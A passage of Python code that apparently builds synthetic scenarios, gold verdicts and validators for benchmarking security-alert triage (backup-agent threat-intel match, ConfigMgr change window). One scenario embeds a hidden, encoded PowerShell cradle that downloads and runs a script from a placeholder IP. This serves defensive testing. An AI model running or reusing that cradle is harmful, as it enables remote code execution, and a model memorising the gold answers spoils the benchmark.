    "triage_path": "TRIAGE-2.4 T2 high: unexplained U with visibility limitations (partially decodable command; telemetry gap).",
    "evidence_for": [
        {"claim": "an interactive user launched encoded PowerShell", "refs": [f"{ds}:1"], "check": "parent explorer.exe, -EncodedCommand"},
        {"claim": "only an uninformative prefix of the content decodes", "refs": [f"{ds}:1"], "check": "57 chars = 1 mod 4; prefix $s='AAAA..."},
        {"claim": "follow-on activity can be neither confirmed nor refuted", "refs": [f"{ds}:2"], "check": "telemetry gap covers the day"}],
    "evidence_against": [
        {"claim": "escalating encoded user PowerShell is a triage decision (high here), not proof of malice", "refs": [f"{ds}:1"]},
        {"claim": "the readable prefix is benign-looking, which is weak evidence either way", "refs": [f"{ds}:1"]}],
    "telemetry_gaps": ["full command line", "PowerShell script-block logging (4104)", "network and file telemetry", "user interview / ticket"],
    "what_would_change": [
        "full decode with a download+execute cradle plus an independent indicator -> malicious",
        "complete telemetry and a fully decodable harmless command with no supported suspicious label -> V3b benign (D-6); with the "
        "obfuscated_command label supported, the U stays unexplained -> insufficient_evidence",
        "a FULL-covering approval of this exact command -> explained -> benign"],
    "alternative_outcomes": {"insufficient_evidence": "selected", "malicious": "no independent indicator",
                             "benign": "telemetry incomplete and an unexplained supported U", "conflicting": "not reachable"},
    "label_sensitivity": {"verdict_c4_vs_c1": "INVARIANT", "reachable_verdicts": ["insufficient_evidence"],
                          "reason": "telemetry gap blocks benign under every label assignment; one root cannot establish M",
                          "d0_labels": {"G1": ["obfuscated_command", "command_interpreter_execution"]}, "d0_verdict": "insufficient_evidence",
                          "d0_equals_gold": True, "c4_can_beat_d0": False},
    "changes_from_v6": ["dataset renamed (v7)",
                        "removed the metadata key CommandLineTruncated: it is not a native 4688 field. Truncation is an AEGIS "
                        "derivation from the payload (57 base64 characters = 1 mod 4: not valid base64), recorded in 'decoding'",
                        "gold unchanged (manual review row 4b)"],
    "events": evs})

# 4 ---------------------------------------------------------------------------------------- backup agent vs TI
ds = "v7draft04_backup_agent_ti"
agent = r"C:\Program Files\BackupVendor\bvagent.exe"
TIS = "synthetic_schema: AEGIS TI-match schema"
VEN = "synthetic_schema: AEGIS vendor endpoint-list record"
evs = [
    ev(ds, 1, "2026-03-19T18:00:00Z", provider="ITSM", category="change_record",
       metadata={"change_id": "CHG-2310", "status": "approved", "window_start": "2026-03-20T00:00:00Z", "window_end": "2026-03-20T04:00:00Z",
                 "scope_hosts": ["srv12"], "scope_principals": ["NT AUTHORITY\\SYSTEM"], "mechanism": "vendor installer",
                 "mechanism_images": ["bvsetup.exe"], "publisher": "BackupVendor Ltd",
                 "approved_actions": [{"action_type": "package_install", "package": "BackupVendor Agent", "from_version": "9.3",
                                       "to_version": "9.4.0.112", "installer_image": "bvsetup.exe"}],
                 "description": "Backup agent upgrade 9.3 -> 9.4",
                 "field_provenance": prov(change_id=ITSM, status=ITSM, window_start=ITSM, window_end=ITSM, scope_hosts=ITSM,
                                          scope_principals=ITSM, mechanism=ITSM, mechanism_images=ITSM, publisher=ITSM,
                                          approved_actions=ITSM, description=ITSM)}),
    ev(ds, 2, "2026-03-20T01:05:12Z", event_id=1, hostname="srv12", username="NT AUTHORITY\\SYSTEM", process_name=agent, process_id=3320,
       parent_process=r"C:\Windows\System32\services.exe", parent_process_id=712, command_line=f'"{agent}" --sync --profile nightly',
       provider="Microsoft-Windows-Sysmon", channel="Microsoft-Windows-Sysmon/Operational", category="process_creation",
       metadata={"EventRecordID": 772031, "ProcessGuid": "{5a0e9c21-4b2f-65fa-3c01-000000002a00}", "FileVersion": "9.4.0.112"}),
    ev(ds, 3, "2026-03-20T01:05:20Z", event_id=3, hostname="srv12", username="NT AUTHORITY\\SYSTEM", process_name=agent, process_id=3320,
       source_ip="10.40.1.12", dest_ip="198.51.100.200", dest_port=8443, provider="Microsoft-Windows-Sysmon",
       channel="Microsoft-Windows-Sysmon/Operational", category="network_connection",
       metadata={"EventRecordID": 772032, "ProcessGuid": "{5a0e9c21-4b2f-65fa-3c01-000000002a00}"}),
    ev(ds, 4, "2026-03-20T01:06:00Z", provider="ThreatIntel", category="threat_intel_match", dest_ip="198.51.100.200",
       metadata={"feed": "community-c2-list", "indicator": "198.51.100.200", "indicator_type": "ipv4", "match_type": "exact",
                 "matched_on": "observed_connection", "matched_event": f"{ds}:3", "first_seen": "2026-03-02", "last_seen": "2026-03-18",
                 "confidence": "medium", "source_reliability": "community_unverified", "threat_tags": ["suspected_c2"],
                 "shared_infrastructure": None, "sightings": 3, "finding_basis": "external_sightings",
                 "first_seen_kind": "original_observation", "first_seen_ref": "community-c2-list submission 4471 (original reporter sighting)",
                 "field_provenance": {k: TIS for k in ("feed", "indicator", "indicator_type", "match_type", "matched_on", "matched_event",
                                                       "first_seen", "last_seen", "confidence", "source_reliability", "threat_tags",
                                                       "shared_infrastructure", "sightings", "finding_basis", "first_seen_kind",
                                                       "first_seen_ref")}}),
    ev(ds, 5, "2026-03-01T00:00:00Z", provider="VendorDocs", category="endpoint_reference",
       metadata={"publisher": "BackupVendor Ltd", "process": "bvagent.exe", "list_version": "2026-03-01", "covers_versions": ["9.3"],
                 "endpoints": ["203.0.113.40", "203.0.113.41"], "source": "vendor_official",
                 "retrieved_at": "2026-03-05T10:00:00Z", "document_sha256": sha("BackupVendor endpoint list 2026-03-01"),
                 "field_provenance": dict({k: VEN for k in ("publisher", "process", "list_version", "covers_versions", "endpoints", "source",
                                                            "retrieved_at")},
                                          document_sha256="aegis_derived: SHA-256 of the retrieved vendor document, computed by AEGIS at retrieval")}),
]
U = by_uid(evs)
f4 = command_features(evs[1]["command_line"])
assert not f4.encoded_command and not f4.download_cradle and not f4.hidden_window
cov4, dims4 = change_applicability(U[f"{ds}:1"], U[f"{ds}:2"])
assert cov4 == "UNRELATED" and dims4["mechanism"] == "mismatch", (cov4, dims4)
el4, eldims4 = endpoint_list_applicability(U[f"{ds}:5"], U[f"{ds}:3"], U[f"{ds}:2"])
assert el4 == "NOT_COVERING" and eldims4["authentic"] == "match" and eldims4["version_current"] == "mismatch", (el4, eldims4)
assert eldims4["publisher"] == "not_observable", eldims4     # no admissible code-signature record (CTX-1.5)
rf4 = red_flags(evs, applicable_lists=[(U[f"{ds}:5"], el4)])
assert rf4 == {}, rf4
assert ti_evidence_independent(U[f"{ds}:4"], U[f"{ds}:3"])
tier4, age4, grade4 = ti_tier(U[f"{ds}:4"], U[f"{ds}:3"])
assert tier4 == "medium" and grade4 == "unverified" and 2.0 <= age4 < 2.1, (tier4, age4, grade4)
S.append({
    "draft_id": ds, "title": "Backup agent (just upgraded to 9.4) connects to an IP a community feed lists as suspected C2",
    "gold": {"verdict": "insufficient_evidence", "compromise_assessment": "undetermined", "triage_priority": "medium"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [f"{ds}:2"], "behaviour_instance": "process start of bvagent.exe 9.4",
         "summary": "bvagent.exe (FileVersion 9.4) started by services.exe with --sync --profile nightly; code signature not evidenced",
         "expected_labels": ["unknown_behaviour"], "acceptable_labels": ["unknown_behaviour", "trusted_signed_software", "sanctioned_admin_activity"],
         "incorrect_labels_note": "trusted_signed_software is acceptable as a model guess but has no verdict effect and is not grounded: no admissible signature record"},
        {"group": "G2", "event_uids": [f"{ds}:3"], "behaviour_instance": "network flow of that process instance",
         "summary": "bvagent.exe -> 198.51.100.200:8443 (public)", "expected_labels": ["unknown_behaviour"],
         "acceptable_labels": ["unknown_behaviour", "insufficient_information", "trusted_signed_software"],
         "acceptable_labels_c3_c4": ["unknown_behaviour", "insufficient_information", "trusted_signed_software", "known_malicious_indicator"],
         "incorrect_labels_note": "ingress_tool_transfer is unsupported; known_malicious_indicator carries no weight (D-11)"}],
    "context_records": [
        {"record": "X1", "event_uids": [f"{ds}:1"], "kind": "change_record", "facts": "approved change covers INSTALLING 9.4 via bvsetup.exe"},
        {"record": "X2", "event_uids": [f"{ds}:4"], "kind": "threat_intel_match",
         "facts": "TI tier MEDIUM, grade UNVERIFIED (exact, 2.05 days, medium confidence, community_unverified source, sharing unknown)"},
        {"record": "X3", "event_uids": [f"{ds}:5"], "kind": "endpoint_reference",
         "facts": "authentic vendor list, but covers 9.3 only, and the publisher cannot be checked (no admissible signature record) -> NOT_COVERING"}],
    "context_applicability": [
        {"record": "X1", "applies_to": f"{ds}:2", "result": cov4, "dimensions": dims4, "note": "the upgrade does not cover the agent's nightly sync"},
        {"record": "X3", "applies_to": f"{ds}:3", "result": el4, "dimensions": eldims4,
         "note": "authentic and recent but not current for the observed version, and publisher not observable: neither mitigation of the TI match nor RF6"}],
    "provenance": {"process_provenance_verified": False,
                   "note": ("process provenance (valid signature + services.exe parent) is NOT established: Sysmon 1 carries no "
                            "signature fields, and no admissible code-signature source is verified in this experiment")},
    "expected_indicators": [{"id": "TI-medium-unverified", "tier": "medium TI, unverified grade (non-contributing: never part of M)",
                             "refs": [f"{ds}:4", f"{ds}:3"], "root": "OBS:198.51.100.200", "label_free": True}],
    "expected_red_flags": rf_view(rf4),
    "activity_states": {"connection_observed": True, "transfer_confirmed": False},
    "aggregation_path": ("AGG-2.4: one unexplained medium-TI match of UNVERIFIED grade (label-free; R-4: community-only TI never contributes "
                         "to M); no other indicator; no applicable mitigation -> not benign (unexplained indicator) and no M -> V4."),
    "compromise_path": "COMP-1.5: V4 -> undetermined.",
    "triage_path": ("TRIAGE-2.4 T3 medium: an unexplained medium TI match (unverified grade). The AGG visibility limitation "
                    "(reference_data_not_covering) is a descriptive NOT_COVERING fact; its CTX sub-label (not current for the observed "
                    "version) rests on the unverified Sysmon field FileVersion (blocker B-1), so it is not verified evidence that "
                    "reference data is not current and it is none of the four visibility limitations §5.9 names. No T1 or T2 clause "
                    "holds."),
    "evidence_for": [
        {"claim": "a medium-tier but unverified TI listing matches the destination exactly and recently", "refs": [f"{ds}:3", f"{ds}:4"],
         "check": "tier medium, grade unverified"},
        {"claim": "no applicable context covers or mitigates the connection", "refs": [f"{ds}:1", f"{ds}:5"], "check": "UNRELATED; NOT_COVERING"},
        {"claim": "the process image path and parent are those of the vendor agent; its signature is not evidenced", "refs": [f"{ds}:2"],
         "check": "image path; parent services.exe; FileVersion 9.4"}],
    "evidence_against": [
        {"claim": "malicious reading: a compromised 9.4 package would look like this", "refs": [f"{ds}:2", f"{ds}:3"]},
        {"claim": "benign reading: 9.4 may use a new endpoint and the community listing may be a false positive", "refs": [f"{ds}:4", f"{ds}:5"]}],
    "telemetry_gaps": ["current vendor endpoint list for 9.4", "hash of the 9.4 binary vs vendor publication", "DNS / TLS SNI",
                       "owner and sharing status of 198.51.100.200", "flow volume / proxy record"],
    "what_would_change": [
        "an authentic, current 9.4 list containing the IP exactly -> medium TI mitigated (D-5) -> benign if nothing else",
        "an authentic, current 9.4 list not containing it -> RF6 on the same observable as the TI match -> still one observable -> insufficient, high",
        "the same listing from a vetted source with shared_infrastructure explicitly false -> corroboration-grade medium TI -> one U -> "
        "still insufficient (a single U), triage medium (the NOT_COVERING reference-data limitation is not verified stale, B-1)",
        "HIGH-tier TI -> S2 -> malicious, compromise undetermined (R-6: a contact alone), critical; a vendor list does not change this "
        "(S2 is never explained, and a vendor list is not an authorisation, so it cannot make the case conflicting)",
        "a corroboration-grade indicator on another root -> M -> malicious",
        "an admissible code-signature record (valid, publisher BackupVendor Ltd) would establish process provenance; with a current 9.4 "
        "list it would let the list apply - none is available in this experiment (blocker B-3)"],
    "alternative_outcomes": {"insufficient_evidence": "selected", "conflicting": "not reachable: no FULL-covered authorised action is involved",
                             "malicious": "unverified medium TI never contributes to M (R-4)", "benign": "no applicable mitigation; unexplained TI"},
    "label_sensitivity": {"verdict_c4_vs_c1": "INVARIANT", "reachable_verdicts": ["insufficient_evidence"],
                          "d0_labels": {"G1": ["unknown_behaviour"], "G2": ["unknown_behaviour"]},
                          "d0_verdict": "insufficient_evidence", "d0_equals_gold": True, "c4_can_beat_d0": False},
    "changes_from_v6": ["dataset renamed (v7)",
                        "removed Signed / SignatureStatus / Publisher from the Sysmon 1 record: Sysmon process-creation events are not "
                        "known to carry signature fields (unverifiable here; see the telemetry field register). Process provenance is "
                        "therefore not established and the vendor list is also NOT_COVERING on the publisher dimension",
                        "D0's G1 label becomes unknown_behaviour (DL-2.0's valid-signature rule cannot fire); verdict unchanged",
                        "first-seen provenance fields kept (disclosed in rev 4.4: without them the match fails closed and the gold "
                        "would be insufficient_evidence / undetermined / low)",
                        "gold unchanged (manual review row 8c)"],
    "changes_from_v7": ["revision v8 (design revision 4.8): gold triage_priority high -> medium; triage_path and the what_would_change "
                        "line that said 'triage high (visibility limitation)' restated for T3; events, scenario identifier, context "
                        "records, labels and every other field unchanged (manual review row 8c, docs/policy_table_review_rev4_8.md)"],
    "events": evs})

# 5 ---------------------------------------------------------------------------------------- change window + public download
ds = "v7draft05_change_window_public_download"
script5 = ("(New-Object Net.WebClient).DownloadFile('http://198.51.100.23/inv.ps1','C:\\Users\\Public\\inv.ps1'); "
           "& 'C:\\Users\\Public\\inv.ps1'")
cmd5 = "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand " + b64ps(script5)
G5 = "{3e7d2b90-88c1-65fd-7d02-000000003f00}"
PXY = "synthetic_schema: AEGIS normalised transparent-proxy record"
evs = [
    ev(ds, 1, "2026-03-21T15:00:00Z", provider="ITSM", category="change_record",
       metadata={"change_id": "CHG-2335", "status": "approved", "window_start": "2026-03-22T09:00:00Z", "window_end": "2026-03-22T13:00:00Z",
                 "scope_hosts": ["ws44"], "mechanism": "ConfigMgr", "mechanism_images": ["ccmexec.exe"],
                 "description": "ConfigMgr inventory script rollout",
                 "field_provenance": prov(change_id=ITSM, status=ITSM, window_start=ITSM, window_end=ITSM, scope_hosts=ITSM,
                                          mechanism=ITSM, mechanism_images=ITSM, description=ITSM)}),
    ev(ds, 2, "2026-03-22T10:21:07Z", event_id=1, hostname="ws44", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=6602,
       parent_process=CCM, parent_process_id=2210, command_line=cmd5, provider="Microsoft-Windows-Sysmon",
       channel="Microsoft-Windows-Sysmon/Operational", category="process_creation",
       metadata={"EventRecordID": 990411, "ProcessGuid": G5, "IntegrityLevel": "System"}),
    ev(ds, 3, "2026-03-22T10:21:09Z", event_id=3, hostname="ws44", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=6602,
       source_ip="10.30.4.44", dest_ip="198.51.100.23", dest_port=80, provider="Microsoft-Windows-Sysmon",
       channel="Microsoft-Windows-Sysmon/Operational", category="network_connection", metadata={"EventRecordID": 990412, "ProcessGuid": G5}),
    ev(ds, 4, "2026-03-22T10:21:09Z", source_ip="10.30.4.44", dest_ip="198.51.100.23", dest_port=80, provider="WebProxy", category="proxy_http",
       metadata={"source_record_id": "pxy-20260322-0004411", "proxy_mode": "transparent", "method": "GET",
                 "url": "http://198.51.100.23/inv.ps1", "status": 200, "bytes_received": 4812, "content_type": "text/plain"}),
    ev(ds, 5, "2026-03-22T10:21:10Z", event_id=11, hostname="ws44", username="NT AUTHORITY\\SYSTEM", process_name=PS, process_id=6602,
       provider="Microsoft-Windows-Sysmon", channel="Microsoft-Windows-Sysmon/Operational", category="file_creation",
       metadata={"EventRecordID": 990413, "ProcessGuid": G5, "TargetFilename": "C:\\Users\\Public\\inv.ps1"}),
]
U = by_uid(evs)
f5 = command_features(cmd5)
assert f5.encoded_command and f5.download_cradle and f5.hidden_window and f5.decoded_text == script5 and f5.ips == ["198.51.100.23"]
st5 = activity_states(U[f"{ds}:2"], evs)
assert st5["download_attempted"] and st5["transfer_confirmed"] and st5["transfer_evidence_uids"] == [f"{ds}:4"], st5
assert st5["file_written_at_entailed_path_uids"] == [f"{ds}:5"] and st5["execution_instructed"], st5
assert st5["download_requested"] and not st5["execution_observed"] and not st5["harmful_execution_confirmed"], st5
# R-5: the stager's own process start (event 2) is never counted as execution of the downloaded content
assert f"{ds}:2" not in st5["execution_evidence_uids"]
assert st5["concealment"] == ["encoded_command", "hidden_window"] and st5["connection_to_cradle_host_uids"] == [f"{ds}:3"]
assert len({process_identity(U[f"{ds}:{n}"], evs) for n in (2, 3, 5)}) == 1
cov5, dims5 = change_applicability(U[f"{ds}:1"], U[f"{ds}:2"])
assert cov5 == "PARTIAL" and dims5["principal"] == "undeclared" and dims5["action"] == "undeclared", (cov5, dims5)
rf5 = red_flags(evs)
assert rf_view(rf5) == {f"{ds}:2": ["RF1_download_cradle", "RF2_hidden_window"],
                        f"{ds}:3": ["RF4_public_destination_of_encoded_or_cradle_process"],
                        f"{ds}:5": ["RF5_script_or_executable_in_user_writable_path"]}, rf5
assert rf_roots(rf5) == [f"PI:ws44|guid:{G5}"]
S.append({
    "draft_id": ds, "title": "During a ConfigMgr change window, CcmExec-launched hidden PowerShell downloads a script from a public IP and instructs its execution",
    "gold": {"verdict": "insufficient_evidence", "compromise_assessment": "undetermined", "triage_priority": "high"},
    "telemetry_groups": [
        {"group": "G1", "event_uids": [f"{ds}:2"], "behaviour_instance": "process start (ProcessGuid ...3f00)",
         "summary": "CcmExec -> powershell -WindowStyle Hidden -EncodedCommand (decodes to DownloadFile http://198.51.100.23/inv.ps1 -> C:\\Users\\Public\\inv.ps1; & that file)",
         "expected_labels": ["ingress_tool_transfer", "obfuscated_command"],
         "acceptable_labels": ["ingress_tool_transfer", "obfuscated_command", "command_interpreter_execution"],
         "incorrect_labels_note": "sanctioned_admin_activity is wrong for this group and carries no weight"},
        {"group": "G2", "event_uids": [f"{ds}:3", f"{ds}:4"], "behaviour_instance": "one network behaviour: connection + its HTTP transaction",
         "summary": "powershell (same instance) -> 198.51.100.23:80; transparent proxy GET /inv.ps1 200, 4,812 bytes",
         "expected_labels": ["ingress_tool_transfer"], "acceptable_labels": ["ingress_tool_transfer", "unknown_behaviour", "command_interpreter_execution"]},
        {"group": "G3", "event_uids": [f"{ds}:5"], "behaviour_instance": "file write at the path named in the command",
         "summary": r"powershell (same instance) creates C:\Users\Public\inv.ps1",
         "expected_labels": ["ingress_tool_transfer"], "acceptable_labels": ["ingress_tool_transfer", "unknown_behaviour"]}],
    "context_records": [{"record": "X1", "event_uids": [f"{ds}:1"], "kind": "change_record",
                         "facts": "approved change: ws44, 09:00-13:00, ConfigMgr/ccmexec.exe; no principal, no approved action, no destinations"}],
    "context_applicability": [{"record": "X1", "applies_to": f"{ds}:2", "result": cov5, "dimensions": dims5,
                               "note": "PARTIAL: cannot explain the activity; equally, it is not evidence of malicious intent"}],
    "provenance": {"process_identity": st5["process_identity"], "red_flag_roots": rf_roots(rf5),
                   "entailment": "the destination and the file path appear literally in the decoded command"},
    "expected_indicators": [
        {"id": "P2", "tier": "suspicious pattern (one indicator; does not establish M alone)", "refs": [f"{ds}:2", f"{ds}:3", f"{ds}:4", f"{ds}:5"],
         "anchor": "G1 labelled ingress_tool_transfer or obfuscated_command",
         "facts": "download + execute instructed; connection from the same instance to the cradle host within 2 s; concealment; transfer confirmed"}],
    "expected_red_flags": rf_view(rf5),
    "activity_states": {k: st5[k] for k in ("download_requested", "download_attempted", "transfer_confirmed", "execution_instructed",
                                             "execution_observed", "harmful_execution_confirmed")},
    "independence_analysis": {
        "P2": {"behaviour_provenance": "root PI ...3f00", "evidence_provenance": "local: Sysmon 1 990411 (decoded command), Sysmon 3 990412, proxy pxy-20260322-0004411",
               "observables": ["process ...3f00", "destination 198.51.100.23", "file C:\\Users\\Public\\inv.ps1"]},
        "candidate_corroborators": [
            {"candidate": "RF1/RF2 (cradle, hidden window)", "result": "not independent: same root and derived from the P2 command (I-1, I-6)"},
            {"candidate": "RF4 (public destination)", "result": "not independent: same root (consequence of the P2 command); also single-counted with any TI on that destination (I-3)"},
            {"candidate": "RF5 (script written to C:\\Users\\Public)", "result": "not independent: the path is entailed by the P2 command -> same root (I-1)"},
            {"candidate": "change record X1", "result": "PARTIAL context: neither benign explanation nor malicious evidence"},
            {"candidate": "external TI on 198.51.100.23 or on the transferred file's hash", "result": "none present"}],
        "conclusion": "no independent positive corroboration -> the SP stays one indicator -> no M"},
    "aggregation_path": ("AGG-2.4: P2 is established as a suspicious pattern (one indicator; an SP never establishes M alone, R-1). "
                         "Every red flag shares its behaviour root or is derived from its command, so none corroborates it (I-1, I-6). "
                         "No external TI exists that could corroborate it under the same-observable rule (I-2). The change is PARTIAL: "
                         "no benign explanation, no evidence of intent -> no M -> V4 insufficient_evidence."),
    "compromise_path": ("COMP-1.5: maliciousness is not established, so no compromise level applies -> undetermined. Activity states are "
                        "reported separately: download requested, download attempted, transfer confirmed, execution instructed; "
                        "execution NOT observed (R-5: the stager's own process start is not execution of the downloaded content); "
                        "harmful execution not confirmed. Neither transfer confirmation nor execution instruction establishes "
                        "execution or compromise."),
    "triage_path": ("TRIAGE-2.4 T2 high (R-3): an unexplained suspicious pattern. T1 critical is NOT met: no execution of the "
                    "downloaded content is observed, no known malicious content, no S, no M-establishing pattern, compromise not "
                    "probable/confirmed, and the uncovered red flags sit on one provenance root (fewer than 3)."),
    "evidence_for": [
        {"claim": "a concealed download-and-execute command ran under the ConfigMgr client", "refs": [f"{ds}:2"], "check": "decoded DownloadFile + &; encoded + hidden"},
        {"claim": "content was transferred to the host", "refs": [f"{ds}:3", f"{ds}:4", f"{ds}:5"], "check": "connection; HTTP 200, 4,812 bytes; file at target path"},
        {"claim": "no record explains this action, and nothing shows what the content did", "refs": [f"{ds}:1"], "check": "PARTIAL; no execution evidence"}],
    "evidence_against": [
        {"claim": "for 'insufficient': the pattern is strongly suspicious and its context is unapproved; many analysts would call it malicious",
         "refs": [f"{ds}:2", f"{ds}:3"]},
        {"claim": "for 'insufficient': the activity falls in an approved ConfigMgr window for this host, so a legitimate but undocumented script is possible",
         "refs": [f"{ds}:1", f"{ds}:2"]}],
    "telemetry_gaps": ["PowerShell script-block logging (would show inv.ps1 content and execution)", "hash/content of inv.ps1",
                       "ConfigMgr script approval and status records for ws44", "reputation and owner of 198.51.100.23"],
    "what_would_change": [
        "verdict -> malicious (any ONE of): (a) a high-tier TI match (S2) on 198.51.100.23; (b) a corroboration-grade medium TI match on "
        "198.51.100.23 (vetted source, exact, matched on connection record 990412, <= 90 days, confidence >= medium, "
        "shared_infrastructure explicitly false, finding_basis external and first_seen before 10:21:07 - the same-observable "
        "exception I-2); (c) such a TI match on the SHA-256 of inv.ps1, only if an admissible content-hash record (here an EDR file "
        "record with documented hash, algorithm, path, time and process fields; NOT Sysmon 29, which covers only PE files) of "
        "C:\\Users\\Public\\inv.ps1 from the same process instance after the transfer ties the hash to the transferred content (I-2f); or "
        "(d) an independent supported U or SP, or an independent uncovered red flag, on a different root and observable. TI on the "
        "destination and on the payload hash together count once (I-4). NOT sufficient: unverified/community medium TI; TI whose "
        "finding derives from this telemetry; more red flags on the same root; transfer confirmation; execution instruction. "
        "(Payload analysis is outside this experiment's scope and is not an evidence pathway.)",
        "compromise -> attempted: maliciousness established (above) while execution of inv.ps1 is still not observed (download attempted "
        "or transfer confirmed is the attempt evidence)",
        "compromise -> probable: maliciousness established AND execution of inv.ps1 observed (PowerShell 4104 script-block record for "
        "that path/content, a process whose image or script argument is the file, or an AMSI/EDR execution record)",
        "compromise -> confirmed: harmful execution confirmed (execution observed AND an S, M-establishing pattern, or corroborated U "
        "attributable to the executed content)",
        "triage -> critical: execution of inv.ps1 observed (even before maliciousness is established); known malicious content (S2 "
        "on the tied hash of inv.ps1); any S; or >= 3 distinct uncovered red-flag roots",
        "verdict -> benign: an approval that FULLY covers this exact script text (content-linked; destination and path entailed) and is "
        "consistent with what ran",
        "verdict -> conflicting: such a FULL approval plus independently established harmful activity outside its scope, linked to it"],
    "alternative_outcomes": {
        "insufficient_evidence": "selected: one suspicious pattern, no independent positive malicious evidence, no explanation",
        "malicious": "rejected: would need positive malicious evidence beyond an unauthorised-looking download (D-13 principle)",
        "conflicting": "rejected: PARTIAL context is not legitimate authorisation",
        "benign": "rejected: no applicable explanation; uncovered red flags"},
    "label_sensitivity": {"verdict_c4_vs_c1": "INVARIANT", "reachable_verdicts": ["insufficient_evidence"],
                          "triage_c4_vs_c1": ("INVARIANT (high with a supported anchor on G1 via the unexplained SP; high without it "
                                              "via the uncovered red flags)"),
                          "d0_labels": {"G1": ["ingress_tool_transfer", "obfuscated_command", "command_interpreter_execution"],
                                        "G2": ["unknown_behaviour"], "G3": ["unknown_behaviour"]},
                          "d0_verdict": "insufficient_evidence", "d0_equals_gold": True, "c4_can_beat_d0": False},
    "changes_from_v6": [
        "dataset renamed (v7); events unchanged in content; gold unchanged (manual review row 9a)",
        "proxy record 4 is attributed to the PowerShell instance only because exactly one process (that instance) has a connection with "
        "the same source IP, destination IP and port within 5 s (PROV-1.4, decision 6); activity states now list file created and "
        "content hash recorded separately (decision 7)"],
    "events": evs})


# ================================================================================================ validators
def validate_context_provenance(sid: str, e: dict) -> None:
    md = e.get("metadata") or {}
    fp = md.get("field_provenance")
    assert isinstance(fp, dict), f"{sid} {e['event_uid']}: context record lacks field_provenance"
    keys = set(md) - {"field_provenance"}
    assert set(fp) == keys, f"{sid} {e['event_uid']}: field_provenance must cover exactly the record's fields: {sorted(keys ^ set(fp))}"
    for k, v in fp.items():
        assert isinstance(v, str) and v.startswith(PROVENANCE_PREFIXES), f"{sid} {e['event_uid']}: bad provenance for {k}: {v!r}"
    allowed = CONFIGMGR_DOCUMENTED.get(e["category"])
    if allowed is not None:
        undocumented_native = [k for k, v in fp.items() if v.startswith("documented:") and k not in allowed]
        assert not undocumented_native, f"{sid} {e['event_uid']}: fields claimed as documented ConfigMgr fields: {undocumented_native}"
    # every hash-like field must be declared AEGIS-derived (no product-native hash is asserted anywhere)
    bad_hash = [k for k in keys if HASH_FIELD.search(k) and not fp[k].startswith("aegis_derived:")]
    assert not bad_hash, f"{sid} {e['event_uid']}: hash fields not declared aegis_derived: {bad_hash}"
    # ConfigMgr records never carry a script identifier / hash / version field (none is documented), whatever its provenance
    if e["category"] in CONFIGMGR_KINDS:
        ids = [k for k in keys if SCRIPT_ID_FIELD.search(k) or HASH_FIELD.search(k)]
        assert not ids, f"{sid} {e['event_uid']}: script identifier/hash fields on a ConfigMgr record: {ids}"
    if e["category"] == "approved_script_content":
        assert sha(md["script_text"]) == md["script_text_sha256_derived"], f"{sid} {e['event_uid']}: derived hash does not recompute"


def validate_telemetry_fields(sid: str, e: dict) -> None:
    """Decision 5: every metadata key of a telemetry record must be registered for its record type (with its verification status),
    and keys known not to be native to that record type are rejected."""
    key = (e.get("provider"), e.get("event_id"))
    reg = TELEMETRY_FIELDS.get(key)
    assert reg is not None, f"{sid} {e['event_uid']}: telemetry record type {key} has no field register entry"
    keys = set(e.get("metadata") or {})
    bad = keys & FORBIDDEN_NATIVE.get(key, set())
    assert not bad, f"{sid} {e['event_uid']}: fields not native to {key}: {sorted(bad)}"
    unknown = keys - set(reg)
    assert not unknown, f"{sid} {e['event_uid']}: unregistered fields on {key}: {sorted(unknown)}"


def validate_scenario(s: dict) -> None:
    sid = s["draft_id"]
    for k in REQUIRED_SECTIONS:
        assert k in s, f"{sid}: missing required section {k}"
    g = s["gold"]
    assert g["verdict"] in VERDICTS and g["compromise_assessment"] in COMPROMISE and g["triage_priority"] in TRIAGE, f"{sid}: invalid gold {g}"
    # COMP-1.5 / TRIAGE-2.4 invariants on gold (consistency checks, not a policy engine)
    expected_comp = {"benign": {"none_observed"}, "insufficient_evidence": {"undetermined"}, "conflicting": {"undetermined"},
                     "malicious": {"attempted", "probable", "confirmed", "undetermined"}}
    assert g["compromise_assessment"] in expected_comp[g["verdict"]], f"{sid}: compromise {g['compromise_assessment']} with verdict {g['verdict']}"
    if g["verdict"] == "benign":
        assert g["triage_priority"] == "low", f"{sid}: benign must be low triage"
    if g["compromise_assessment"] in {"probable", "confirmed"}:
        assert g["triage_priority"] == "critical", f"{sid}: probable/confirmed compromise must be critical"
    if g["verdict"] in {"malicious", "conflicting"}:
        assert g["triage_priority"] in {"high", "critical"} or (g["verdict"] == "malicious" and g["compromise_assessment"] == "attempted"
                                                                and s.get("attempted_only_p1")), f"{sid}: D-17 violated"
    for e in s["events"]:
        check_event(e)
    uids = [e["event_uid"] for e in s["events"]]
    assert len(uids) == len(set(uids)), f"{sid}: duplicate event uids"
    assert all(u.startswith(sid + ":") and e["dataset"] == sid for u, e in zip(uids, s["events"])), f"{sid}: foreign uid/dataset"
    evs = s["events"]
    for i, a in enumerate(evs):
        for b in evs[i + 1:]:
            st = duplicate_status(a, b)
            assert st == "distinct", f"{sid}: {a['event_uid']} / {b['event_uid']} are a record {st}"
    members = [u for g in s["telemetry_groups"] for u in g["event_uids"]] + [u for c in s["context_records"] for u in c["event_uids"]]
    assert sorted(members) == sorted(uids), f"{sid}: groups/context records must partition the events"
    U = by_uid(evs)
    for c in s["context_records"]:
        assert c["kind"] in CONTEXT_KINDS and all(U[u]["category"] == c["kind"] for u in c["event_uids"]), f"{sid}: context kind mismatch"
        for u in c["event_uids"]:
            validate_context_provenance(sid, U[u])
    for g in s["telemetry_groups"]:
        assert all(U[u]["category"] not in CONTEXT_KINDS for u in g["event_uids"]), f"{sid} {g['group']}: context record in a telemetry group"
        for u in g["event_uids"]:
            validate_telemetry_fields(sid, U[u])
        for k in ("expected_labels", "acceptable_labels", "acceptable_labels_c3_c4"):
            bad = set(g.get(k, [])) - LABELS
            assert not bad, f"{sid} {g['group']}: labels outside the taxonomy: {bad}"
        assert set(g["expected_labels"]) <= set(g["acceptable_labels"]), f"{sid} {g['group']}: expected not acceptable"
    refs = [u for x in s["evidence_for"] for u in x["refs"]] + [u for x in s["evidence_against"] for u in x["refs"]]
    refs += [u for x in s["expected_indicators"] for u in x.get("refs", [])] + list(s["expected_red_flags"])
